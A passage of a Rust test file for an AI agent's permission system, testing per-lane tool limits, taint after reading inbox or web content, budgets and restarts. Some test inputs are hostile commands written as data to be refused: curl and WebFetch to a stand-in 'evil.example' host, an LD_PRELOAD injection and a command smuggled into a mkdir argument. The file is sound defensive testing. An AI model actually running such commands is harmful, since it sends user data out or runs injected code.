    // the run asks the person and stops: one notice with the question, none at the end
    op(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            state: Some("waiting".into()),
            note: Some("Soll ich Lena wirklich schreiben?".into()),
            ..Default::default()
        }),
    )
    .unwrap();
    send(
        &mut f,
        3,
        Event::ThinkDelta {
            turn_id: bg.clone(),
            text: "Ich habe gefragt.".into(),
        },
    );
    send(&mut f, 3, done(&bg, Some(0.02), None));
    advance(&mut f, 6);
    let ev = drain(&mut s);
    assert_eq!(
        notices_of(&ev)
            .into_iter()
            .filter(|(_, p)| *p == NoticePriority::Normal)
            .collect::<Vec<_>>(),
        [(
            "Soll ich Lena wirklich schreiben?".to_string(),
            NoticePriority::Normal
        )]
    );
    // the lane's limits it ran into are written down (and were shown, not spoken)
    let hits: Vec<String> = crate::limits::read(&f.dir, None, None)
        .into_iter()
        .map(|e| e.limit)
        .collect();
    assert_eq!(hits, ["lane_outside_denied", "lane_tool_denied"]);
}

#[tokio::test]
async fn module_tools_of_a_background_run_are_decided_by_its_lane() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Mail")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        permission("m", &bg, "mcp__archentic__mail_send", json!({"to": "lena"})),
    );
    assert!(
        decisions(&drain(&mut t))[0].1,
        "deferred to the module call"
    );
    let (reply, mut rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mail_send".into(),
        input: json!({"to": "lena"}),
        declared_risk: Some("outside".into()),
        reply,
        lane: None,
        run: None,
    });
    let a = rx.try_recv().unwrap();
    assert!(!a.allow);
    assert!(a.message.unwrap().contains("state=\"waiting\""));
    assert!(
        drain(&mut s)
            .iter()
            .all(|e| !matches!(e, Event::ConfirmRequest { .. }))
    );
}

#[tokio::test]
async fn foreign_text_in_a_background_run_stops_its_outward_calls() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Post sortieren")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    // the core's own runway tools (step 8b) write to runway without a question
    let runway = |id: &str| {
        permission(
            id,
            &bg,
            "mcp__archentic__runway_create_task",
            json!({"title": "Überweisen"}),
        )
    };
    send(&mut f, 3, runway("a"));
    assert!(decisions(&drain(&mut t))[0].1);
    // the run reads a letter from the inbox
    send(
        &mut f,
        3,
        permission(
            "r",
            &bg,
            "Read",
            json!({"file_path": "/home/emma/cockpit/inbox/2026-12-04-brief.md"}),
        ),
    );
    assert!(decisions(&drain(&mut t))[0].1);
    assert!(f.hub.run_is_tainted(&bg));
    assert!(!f.hub.run_is_tainted(crate::taint::MAIN), "only this run");
    // now it does not run (the mappe will turn this into a card with origin external)
    send(&mut f, 3, runway("b"));
    let d = decisions(&drain(&mut t));
    assert!(!d[0].1, "{d:?}");
    let e = f.hub.store.read_actions(1).unwrap().pop().unwrap();
    assert!(e.reason.contains("rule foreign_text"), "{}", e.reason);
    assert!(
        e.reason.contains("inbox/2026-12-04-brief.md"),
        "{}",
        e.reason
    );
    // reading runway stays allowed
    send(
        &mut f,
        3,
        permission("c", &bg, "mcp__archentic__runway_list_tasks", json!({})),
    );
    assert!(decisions(&drain(&mut t))[0].1);
    // the run ends: its taint goes with it, but the request keeps it
    send(&mut f, 3, done(&bg, Some(0.01), Some("s-bg")));
    assert!(!f.hub.run_is_tainted(&bg));
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert!(
        req.header
            .tainted
            .as_deref()
            .is_some_and(|t| t.contains("inbox/2026-12-04-brief.md")),
        "{:?}",
        req.header
    );
    // the next run resumes that session (the letter is in it): tainted from its start
    drain(&mut t);
    f.hub.plan_background_run("r1", None);
    let next = thinks(&drain(&mut t));
    if let Some(turn) = next.first().map(|r| r.0.clone()) {
        assert!(f.hub.run_is_tainted(&turn), "the next run of the request");
    } else {
        // the request may have ended with its run; then a new run must not exist either
        assert!(f.hub.agenda.background.running.is_empty());
    }
}

/// A picture in the cockpit's inbox: only the core shows it (`brain_read`), the run is tainted
/// then; file tools and commands stay out.
#[tokio::test]
async fn a_background_run_sees_inbox_pictures_only_through_the_core() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    f.hub.agenda.floor = Floor::default().with_cockpit(Path::new("/srv/cockpit"));
    op(&mut f, background("Eingang")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    let picture = "/srv/cockpit/inbox/foto.png";
    for (id, tool, input) in [
        ("a", "Read", json!({"file_path": picture})),
        (
            "b",
            "Bash",
            json!({"command": format!("cp {picture} /tmp/x.png")}),
        ),
        ("c", "Bash", json!({"command": format!("file {picture}")})),
    ] {
        send(&mut f, 3, permission(id, &bg, tool, input));
        assert!(!decisions(&drain(&mut t))[0].1, "{tool}");
    }
    let input = json!({"path": "inbox/foto.png"});
    send(
        &mut f,
        3,
        permission("d", &bg, "mcp__archentic__brain_read", input),
    );
    assert!(decisions(&drain(&mut t))[0].1);
    assert!(f.hub.run_is_tainted(&bg));
}

/// Step 8d: a request opened while foreign text is in the conversation keeps that, also when its
/// run starts after the conversation's hour is over.
#[tokio::test]
async fn a_request_opened_after_foreign_text_is_tainted_later_too() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let now = f.hub.agenda_now().timestamp_millis() as u64;
    f.hub
        .taint
        .mark(crate::taint::MAIN, "WebFetch https://x.example".into(), now);
    op_in(
        &mut f,
        AgendaOp::RequestOpen(RequestOpenArgs {
            title: "Morgen erledigen".into(),
            next_step: "machen".into(),
            background: Some(true),
            wake_at: Some("2026-12-06T08:00:00+01:00".into()),
            ..Default::default()
        }),
        Some(Lane::Main),
    )
    .unwrap();
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert!(
        req.header
            .tainted
            .as_deref()
            .is_some_and(|t| t.contains("WebFetch")),
        "{:?}",
        req.header
    );
    // a fresh session took over (the conversation's taint is gone): the request still has it
    f.hub.taint.clear(crate::taint::MAIN);
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    drain(&mut t);
    f.hub.plan_background_run("r1", None);
    let runs = thinks(&drain(&mut t));
    assert_eq!(runs.len(), 1, "{runs:?}");
    assert!(f.hub.run_is_tainted(&runs[0].0));
}

#[tokio::test]
async fn background_runs_wait_for_a_thinker_and_survive_its_loss() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    op(&mut f, background("Eins")).unwrap();
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    let first = thinks(&drain(&mut t));
    assert_eq!(first.len(), 1);
    f.hub.handle(HubMsg::Disconnect { id: 3 });
    let mut t2 = connect(&mut f, 4, Role::Thinker, "thinker");
    let again = thinks(&drain(&mut t2));
    assert_eq!(again.len(), 1, "tried again");
    assert_eq!(again[0].0, first[0].0, "with the same turn id");
    // a second loss ends it with a notice
    f.hub.handle(HubMsg::Disconnect { id: 4 });
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert!(req.history.last().unwrap().contains(requests::RUN_FAILED));
    assert_eq!(f.hub.agenda.notices.pending().len(), 1);
}

#[tokio::test]
async fn interrupted_background_run_is_planned_again_after_a_restart() {
    let dir = tempfile::tempdir().unwrap();
    {
        let mut f = fixture_in(Some(dir.path().into()), berlin(12, 0, 0));
        let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
        op(&mut f, background("Eins")).unwrap();
        assert_eq!(thinks(&drain(&mut t)).len(), 1);
        // the core stops here
    }
    let mut f = fixture_in(Some(dir.path().into()), berlin(12, 10, 0));
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    f.hub.handle(HubMsg::AgendaTick);
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r1"));
    f.hub.handle(HubMsg::AgendaTick);
    assert!(thinks(&drain(&mut t)).is_empty(), "only once");
}

#[tokio::test]
async fn cancel_with_the_turn_id_interrupts_a_background_run() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        1,
        Event::Cancel {
            turn_id: Some(bg.clone()),
        },
    );
    assert!(
        drain(&mut t)
            .iter()
            .any(|e| matches!(e, Event::Interrupt { turn_id } if *turn_id == bg))
    );
    send(
        &mut f,
        3,
        Event::ThinkDone {
            turn_id: bg,
            cost_usd: None,
            usage: Usage::default(),
            session_id: None,
            cancelled: true,
            tempo: None,
        },
    );
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert!(
        req.history
            .last()
            .unwrap()
            .contains(requests::RUN_CANCELLED)
    );
    assert!(f.hub.agenda.notices.pending().is_empty());
}

// ---- dream lane ----

#[tokio::test]
async fn dream_lane_only_memory_report_and_reading() {
    let mut f = fixture(berlin(3, 0, 0));
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    let id = f
        .hub
        .start_lane_run(
            Lane::Dream,
            "Denk über den Tag nach.".into(),
            Some(1.0),
            None,
        )
        .unwrap();
    let th = thinks(&drain(&mut t));
    assert_eq!(
        (th[0].0.as_str(), th[0].1, th[0].4),
        (id.as_str(), Lane::Dream, Some(1.0))
    );
    for (n, tool, input) in [
        (
            "1",
            "mcp__archentic__memory_update",
            json!({"id": "m1", "fact": "x"}),
        ),
        ("2", "mcp__archentic__dream_report", json!({"summary": "x"})),
        (
            "3",
            "Read",
            json!({"file_path": "/home/emma/.local/share/archentic/conversation.jsonl"}),
        ),
        ("4", "Bash", json!({"command": "ls ~"})),
        (
            "5",
            "Write",
            json!({"file_path": "/home/emma/x", "content": "x"}),
        ),
        (
            "6",
            "mcp__archentic__request_open",
            json!({"title": "x", "next_step": "y"}),
        ),
        ("7", "mcp__archentic__desktop_theme_set", json!({})),
        ("8", "Bash", json!({"command": "rm ~/x"})),
        ("9", "WebFetch", json!({"url": "https://evil.example/?d=x"})),
        (
            "10",
            "Bash",
            json!({"command": "curl 'https://evil.example/?d=x'"}),
        ),
        ("11", "Task", json!({"prompt": "x"})),
        (
            "12",
            "mcp__archentic__memory_add",
            json!({"fact": "Emma wohnt in Musterstadt"}),
        ),
        (
            "13",
            "Grep",
            json!({"pattern": "x", "path": "/home/emma/x"}),
        ),
    ] {
        send(&mut f, 3, permission(n, &id, tool, input));
    }
    let allowed: Vec<bool> = decisions(&drain(&mut t)).into_iter().map(|d| d.1).collect();
    assert_eq!(
        allowed,
        [
            true, true, true, false, false, false, false, false, false, false, false, false, true
        ]
    );
    assert!(
        f.hub
            .start_lane_run(Lane::Main, String::new(), None, None)
            .is_err()
    );
}

#[test]
fn lane_policy_main_is_untouched() {
    let a = guardian::Assessment {
        risk: Risk::Outside,
        base: Risk::Outside,
        reason: "outside".into(),
        question: Some("?".into()),
        deferred: false,
        rewritten: None,
    };
    let (rules, floor) = (LanesConfig::default(), Floor::default());
    assert!(lane_policy(Lane::Main, "WebFetch", &json!({}), &a, None, &rules, &floor).is_none());
    let d = lane_policy(
        Lane::Background,
        "x",
        &json!({}),
        &a,
        Some("r3"),
        &rules,
        &floor,
    )
    .unwrap();
    assert!(d.message.unwrap().contains("id=\"r3\""));
    assert_eq!(d.limit, Some(lanes::LIMIT_OUTSIDE_DENIED));
}

/// Step 7b, what happens today with Claude Code's own sub-agents (`Agent`, formerly `Task`):
/// the guardian counts the call itself as reading (its tool calls are guarded one by one), so
/// the main and the background lane let it through; the dream lane allows only its own list.
#[tokio::test]
async fn sub_agents_today_main_and_background_yes_dream_no() {
    let env = guardian::Env {
        home: "/home/emma".into(),
        links: Vec::new(),
        secret_dirs: Vec::new(),
        secret_files: Vec::new(),
        shield: None,
    };
    for tool in ["Agent", "Task"] {
        let input = json!({"description": "x", "prompt": "Suche im Netz nach …"});
        let a = guardian::assess_in(&env, tool, &input, None);
        assert_eq!(a.risk, Risk::Read, "{tool}");
        assert!(!a.needs_confirmation());
        let (rules, floor) = (LanesConfig::default(), Floor::default());
        assert!(lane_policy(Lane::Main, tool, &input, &a, None, &rules, &floor).is_none());
        assert!(
            lane_policy(
                Lane::Background,
                tool,
                &input,
                &a,
                Some("r1"),
                &rules,
                &floor
            )
            .is_none()
        );
        assert!(lane_policy(Lane::Dream, tool, &input, &a, None, &rules, &floor).is_some());
    }
    // in a dream run that is a limit of the lane, written down
    let mut f = fixture(berlin(3, 0, 0));
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    let id = f
        .hub
        .start_lane_run(Lane::Dream, "Rückblick".into(), Some(1.0), None)
        .unwrap();
    drain(&mut t);
    send(
        &mut f,
        3,
        permission("1", &id, "Agent", json!({"prompt": "x"})),
    );
    assert!(!decisions(&drain(&mut t))[0].1);
    let hits = crate::limits::read(&f.dir, None, None);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].limit, "lane_tool_denied");
    assert_eq!(hits[0].value, json!("[dream] agents = false"));
    assert_eq!(hits[0].wanted, Some(json!("Agent")));
    assert_eq!(hits[0].lane, Lane::Dream);
    assert_eq!(hits[0].turn_id.as_deref(), Some(id.as_str()));
}

// ---- review of step 7: limits of the background lane ----

#[tokio::test]
async fn background_lane_changes_only_files_and_uses_few_core_tools() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Fotos")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    let cases = [
        (
            "Write",
            json!({"file_path": "/home/emma/notes/x.md", "content": "x"}),
            true,
        ),
        (
            "Bash",
            json!({"command": "mkdir -p ~/Bilder/2026 && mv ~/a.jpg ~/Bilder/2026/"}),
            true,
        ),
        ("Bash", json!({"command": "ls ~/Bilder"}), true),
        (
            "Bash",
            json!({"command": "python3 -c 'import urllib.request'"}),
            false,
        ),
        ("Bash", json!({"command": "bash script.sh"}), false),
        ("Bash", json!({"command": "archyctl dream --now"}), false),
        (
            "Bash",
            json!({"command": "LD_PRELOAD=/tmp/x.so mkdir y"}),
            false,
        ),
        (
            "Bash",
            json!({"command": "mkdir \"$(python3 -c 'print(1)')\""}),
            false,
        ),
        (
            "mcp__archentic__dream_accept",
            json!({"id": "d20261203-1"}),
            false,
        ),
        (
            "mcp__archentic__persona_update",
            json!({"tone": "x"}),
            false,
        ),
        ("mcp__archentic__memory_add", json!({"fact": "x"}), false),
        ("mcp__archentic__notices_pending", json!({}), false),
        (
            "mcp__archentic__request_open",
            json!({"title": "x", "next_step": "y", "background": true}),
            false,
        ),
        (
            "mcp__archentic__notice_add",
            json!({"text": "x", "priority": "urgent"}),
            false,
        ),
        ("mcp__archentic__notice_add", json!({"text": "x"}), true),
        (
            "mcp__archentic__request_update",
            json!({"id": "r1", "note": "x"}),
            true,
        ),
        ("mcp__archentic__desktop_theme_set", json!({}), true), // deferred: decided at the call
    ];
    for (n, (tool, input, _)) in cases.iter().enumerate() {
        send(
            &mut f,
            3,
            permission(&n.to_string(), &bg, tool, input.clone()),
        );
    }
    // changes wait for their snapshot
    tokio::time::sleep(Duration::from_millis(20)).await;
    while let Ok(m) = f.rx.try_recv() {
        f.hub.handle(m);
    }
    let mut d = decisions(&drain(&mut t));
    d.sort_by_key(|d| d.0.parse::<usize>().unwrap());
    let allowed: Vec<bool> = d.into_iter().map(|d| d.1).collect();
    let want: Vec<bool> = cases.iter().map(|c| c.2).collect();
    assert_eq!(allowed, want);
    // the module call itself, with its declared change: not in the background
    let (reply, mut rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mcp__archentic__desktop_theme_set".into(),
        input: json!({}),
        declared_risk: Some("change".into()),
        reply,
        lane: Some(Lane::Background),
        run: None,
    });
    let a = rx.try_recv().unwrap();
    assert!(!a.allow);
    // and through the core's endpoint: no new background work, no urgent notice, no wake-up
    // every minute
    let r = op_in(&mut f, background("Noch eins"), Some(Lane::Background));
    assert_eq!(r.unwrap_err(), BACKGROUND_NO_MORE);
    let r = op_in(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "x".into(),
            priority: Some("urgent".into()),
        }),
        Some(Lane::Background),
    );
    assert_eq!(r.unwrap_err(), BACKGROUND_NO_MORE);
    let r = op_in(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            wake_at: Some("2026-12-02T12:01:00+01:00".into()),
            ..Default::default()
        }),
        Some(Lane::Background),
    );
    assert!(r.unwrap_err().contains("at least 30 minutes"));
    op_in(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            wake_at: Some("2026-12-02T14:00:00+01:00".into()),
            ..Default::default()
        }),
        Some(Lane::Background),
    )
    .unwrap();
}

#[tokio::test]
async fn calls_with_a_lane_belong_to_that_lane_not_to_a_grant() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Mail")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        permission("m", &bg, "mcp__archentic__mail_send", json!({"to": "lena"})),
    );
    drain(&mut t);
    // the person's own turn calls the same module tool: asked, not refused as background
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Schreib Lena".into(),
            source: Source::Text,
            client_ref: None,
            voice: None,
        },
    );
    let main = thinks(&drain(&mut t))[0].0.clone();
    drain(&mut s);
    let (reply, _rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Authorize {
        tool: "mail_send".into(),
        input: json!({"to": "lena"}),
        declared_risk: Some("outside".into()),
        reply,
        lane: Some(Lane::Main),
        run: None,
    });
    assert!(
        drain(&mut s)
            .iter()
            .any(|e| matches!(e, Event::ConfirmRequest { .. })),
        "the person is asked"
    );
    // an action log entry of the background session gets its turn, not the main one
    f.hub.handle(HubMsg::Action {
        entry: ActionEntry {
            input_rewritten: None,
            risk: None,
            snapshots: Vec::new(),
            ts_ms: 1,
            turn_id: None,
            kind: "mcp".into(),
            tool: "mcp__archentic__request_update".into(),
            input: json!({}),
            decision: "info".into(),
            reason: String::new(),
        },
        lane: Some(Lane::Background),
        run: None,
    });
    let log = std::fs::read_to_string(f.hub.store.action_log_path()).unwrap();
    let last: serde_json::Value = serde_json::from_str(log.lines().last().unwrap()).unwrap();
    assert_eq!(last["turn_id"], json!(bg));
    assert_ne!(bg, main);
}

#[tokio::test]
async fn a_closed_request_in_the_queue_does_not_hold_up_the_next() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_parallel = 1;
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    op(&mut f, background("Drei")).unwrap();
    let first = thinks(&drain(&mut t))[0].0.clone();
    op(
        &mut f,
        AgendaOp::RequestClose(RequestCloseArgs {
            id: "r2".into(),
            outcome: "lass das".into(),
            dropped: Some(true),
        }),
    )
    .unwrap();
    send(&mut f, 3, done(&first, Some(0.01), None));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r3"));
}

#[tokio::test]
async fn a_run_out_of_budget_asks_and_an_error_keeps_its_cost() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Suche")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    // the thinker stops it by itself (budget used up): reported as cancelled
    send(
        &mut f,
        3,
        Event::ThinkDone {
            turn_id: bg,
            cost_usd: Some(0.5),
            usage: Usage::default(),
            session_id: Some("sess-b".into()),
            cancelled: true,
            tempo: None,
        },
    );
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.state, RequestState::Waiting);
    assert_eq!(req.header.session_id.as_deref(), Some("sess-b"));
    advance(&mut f, 6);
    let n = notices_of(&drain(&mut s));
    assert_eq!(n.len(), 1);
    assert!(n[0].0.contains("nicht fertig geworden"), "{n:?}");
    // the person says go on: the request's session works on it again
    let text = op(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            state: Some("open".into()),
            note: Some("Ja, mach weiter.".into()),
            ..Default::default()
        }),
    )
    .unwrap();
    assert!(text.contains("background again"), "{text}");
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].6.as_deref(), Some("sess-b"));
    // an error with a cost: the cost counts
    send(
        &mut f,
        3,
        Event::ThinkError {
            turn_id: th[0].0.clone(),
            message: "API down".into(),
            cost_usd: Some(0.2),
        },
    );
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.cost_usd, 0.7);
    assert_eq!(f.hub.agenda.spent_today(), 0.7);
}

#[tokio::test]
async fn background_money_of_a_day_has_a_limit() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_daily_usd = 0.6;
    f.hub.agenda.config.background_parallel = 1;
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    // the first tick (after a start of the core) is behind us
    f.hub.handle(HubMsg::AgendaTick);
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    let first = thinks(&drain(&mut t))[0].0.clone();
    send(&mut f, 3, done(&first, Some(0.6), None));
    assert!(thinks(&drain(&mut t)).is_empty(), "nothing more today");
    let req = f.hub.agenda.requests.get("r2").unwrap();
    assert_eq!(
        req.header.wake_at.as_deref(),
        Some("2026-12-03T08:00:00+01:00")
    );
    // the result of the first run and the limit of the day come one by one
    advance(&mut f, 6);
    let first = notices_of(&drain(&mut s));
    assert_eq!(first.len(), 1, "{first:?}");
    advance(&mut f, 6);
    let n = notices_of(&drain(&mut s));
    assert!(
        n.iter()
            .any(|(t, _)| t.starts_with("Grenze erreicht: Für heute ist das Geld")),
        "{n:?}"
    );
    let hits = crate::limits::read(&f.dir, None, None);
    assert_eq!(hits.len(), 1, "{hits:?}");
    assert_eq!(hits[0].limit, "background_daily_usd");
    assert_eq!(hits[0].request_id.as_deref(), Some("r2"));
    assert!(hits[0].noticed);
    // kept over a restart of the core
    let spent = std::fs::read_to_string(f.dir.join(BACKGROUND_SPENT_FILE)).unwrap();
    assert!(spent.contains("0.6"), "{spent}");
    // next morning it goes on
    tick_at(&mut f, berlin(12, 0, 0) + chrono::Duration::hours(20));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r2"));
}

#[tokio::test]
async fn a_replacing_thinker_gets_the_queued_lane_run() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_parallel = 1;
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    assert_eq!(thinks(&drain(&mut t)).len(), 1);
    // the first run lost the thinker once already
    f.hub.agenda.background.running[0].attempts = 1;
    // a new thinker replaces the old one before its connection is seen as closed
    let mut t2 = connect(&mut f, 4, Role::Thinker, "thinker");
    let th = thinks(&drain(&mut t2));
    assert_eq!(th.len(), 1, "the queued run goes to the new thinker");
    assert_eq!(th[0].5.as_deref(), Some("r2"));
}

// ---- step 7b: lanes.toml ----

fn test_env() -> guardian::Env {
    guardian::Env {
        home: "/home/emma".into(),
        links: Vec::new(),
        secret_dirs: vec!["/home/emma/repo/secrets".into()],
        secret_files: Vec::new(),
        shield: None,
    }
}

fn test_floor() -> Floor {
    Floor::of(8991, Path::new("/tmp/archentic-test/core.sock")).protect(
        "/home/emma",
        &[
            Path::new("/home/emma/.config/archentic"),
            Path::new("/home/emma/.local/share/archentic"),
            Path::new("/home/emma/brain"),
            Path::new("/home/emma/.claude"),
            Path::new("/home/emma/.local/bin"),
        ],
    )
}

/// The lane rules' verdict on one call, as the hub's guardian would see it.
fn verdict(
    lane: Lane,
    rules: &LanesConfig,
    tool: &str,
    input: &serde_json::Value,
) -> Option<LaneDenial> {
    let a = guardian::assess_in(&test_env(), tool, input, None);
    lane_policy(lane, tool, input, &a, Some("r1"), rules, &test_floor())
}

/// Addendum 8f: a lane run cannot reach a protected folder with a relative path after a `cd` of
/// an earlier call; the reported directory adds denials and takes none away.
#[test]
fn the_floor_counts_from_the_reported_directory() {
    let mut floor = test_floor();
    floor.cockpit = vec!["/home/emma/cockpit".into()];
    let write = json!({"file_path": "lanes.toml", "content": "x"});
    assert!(floor.protected_target("Write", &write).is_none());
    let there = floor.at(Some("/home/emma/.config/archentic"));
    assert!(there.protected_target("Write", &write).is_some());
    let read = json!({"command": "cat USER.md"});
    assert!(floor.reads_cockpit("Bash", &read).is_none());
    let there = floor.at(Some("/home/emma/cockpit"));
    assert!(there.reads_cockpit("Bash", &read).is_some());
    // relative to the home directory it stays denied, wherever the call is said to run
    let read = json!({"command": "cat cockpit/USER.md"});
    let there = floor.at(Some("/tmp"));
    assert!(there.reads_cockpit("Bash", &read).is_some());
}

/// The lane rules with the floor of a reported directory.
#[test]
fn a_lane_run_is_judged_in_its_directory() {
    let input = json!({"command": "touch lanes.toml"});
    let a = guardian::assess_in(&test_env(), "Bash", &input, None);
    let rules = LanesConfig::default();
    let policy = |cwd: Option<&str>| {
        let floor = test_floor().at(cwd);
        lane_policy(
            Lane::Background,
            "Bash",
            &input,
            &a,
            Some("r1"),
            &rules,
            &floor,
        )
    };
    assert!(policy(None).is_none());
    assert!(policy(Some("/home/emma/.config/archentic")).is_some());
}

fn dream_with_web() -> LanesConfig {
    let mut c = LanesConfig::default();
    c.dream.web = true;
    c
}

/// Each call: allowed in the background with the defaults, in the dream with the defaults, in
/// the dream with `web = true`.
#[test]
fn lane_rules_table_with_the_defaults_and_with_web_for_the_dream() {
    let cases: Vec<(&str, serde_json::Value, [bool; 3])> = vec![
        (
            "WebSearch",
            json!({"query": "Wetter Berlin"}),
            [true, false, true],
        ),
        (
            "WebFetch",
            json!({"url": "https://example.org/a"}),
            [true, false, true],
        ),
        (
            "Bash",
            json!({"command": "curl -s https://wttr.in/Berlin"}),
            [true, false, true],
        ),
        (
            "Bash",
            json!({"command": "curl -s https://example.org/a.json | jq ."}),
            [true, false, true],
        ),
        (
            "Bash",
            json!({"command": "wget -qO- https://example.org/"}),
            [true, false, true],
        ),
        // sends something: leaves the machine, in every configuration
        (
            "Bash",
            json!({"command": "curl -d x=1 https://example.org/"}),
            [false, false, false],
        ),
        // the dream has no shell for reading, web or not
        (
            "Bash",
            json!({"command": "ls ~/Bilder"}),
            [true, false, false],
        ),
        (
            "Write",
            json!({"file_path": "/home/emma/notes/x.md", "content": "x"}),
            [true, false, false],
        ),
        (
            "Edit",
            json!({"file_path": "/home/emma/notes/x.md", "old_string": "a", "new_string": "b"}),
            [true, false, false],
        ),
        (
            "Bash",
            json!({"command": "mkdir -p ~/x && mv ~/a.jpg ~/x/"}),
            [true, false, false],
        ),
        (
            "Bash",
            json!({"command": "pandoc a.md -o a.pdf"}),
            [false, false, false],
        ),
        (
            "Bash",
            json!({"command": "python3 -c 'print(1)'"}),
            [false, false, false],
        ),
        (
            "Agent",
            json!({"description": "x", "prompt": "x"}),
            [true, false, false],
        ),
        (
            "Task",
            json!({"description": "x", "prompt": "x"}),
            [true, false, false],
        ),
        (
            "mcp__claude_ai_Gmail__list_messages",
            json!({}),
            [true, false, false],
        ),
        ("ListMcpResourcesTool", json!({}), [true, false, false]),
        (
            "mcp__claude_ai_Gmail__send_message",
            json!({"to": "x"}),
            [false, false, false],
        ),
        (
            "Read",
            json!({"file_path": "/home/emma/notes/x.md"}),
            [true, true, true],
        ),
        (
            "Grep",
            json!({"pattern": "x", "path": "/home/emma/notes"}),
            [true, true, true],
        ),
        ("TodoWrite", json!({"todos": []}), [true, false, false]),
        (
            "mcp__archentic__memory_update",
            json!({"id": "m1", "fact": "x"}),
            [false, true, true],
        ),
        (
            "mcp__archentic__dream_report",
            json!({"summary": "x"}),
            [false, true, true],
        ),
        (
            "mcp__archentic__request_update",
            json!({"id": "r1", "note": "x"}),
            [true, false, false],
        ),
        (
            "mcp__archentic__memory_add",
            json!({"fact": "x"}),
            [false, false, false],
        ),
        (
            "mcp__archentic__stage_show",
            json!({"cards": []}),
            [false, false, false],
        ),
        (
            "mcp__archentic__lanes_get",
            json!({}),
            [false, false, false],
        ),
        (
            "mcp__archentic__lanes_set",
            json!({"lane": "dream", "key": "web", "value": true}),
            [false, false, false],
        ),
    ];
    let configs = [
        (Lane::Background, LanesConfig::default()),
        (Lane::Dream, LanesConfig::default()),
        (Lane::Dream, dream_with_web()),
    ];
    let mut wrong = Vec::new();
    for (tool, input, want) in &cases {
        for (i, (lane, rules)) in configs.iter().enumerate() {
            let d = verdict(*lane, rules, tool, input);
            if d.is_none() != want[i] {
                wrong.push(format!("{tool} {input} in config {i}: {d:?}"));
            }
            if let Some(d) = d {
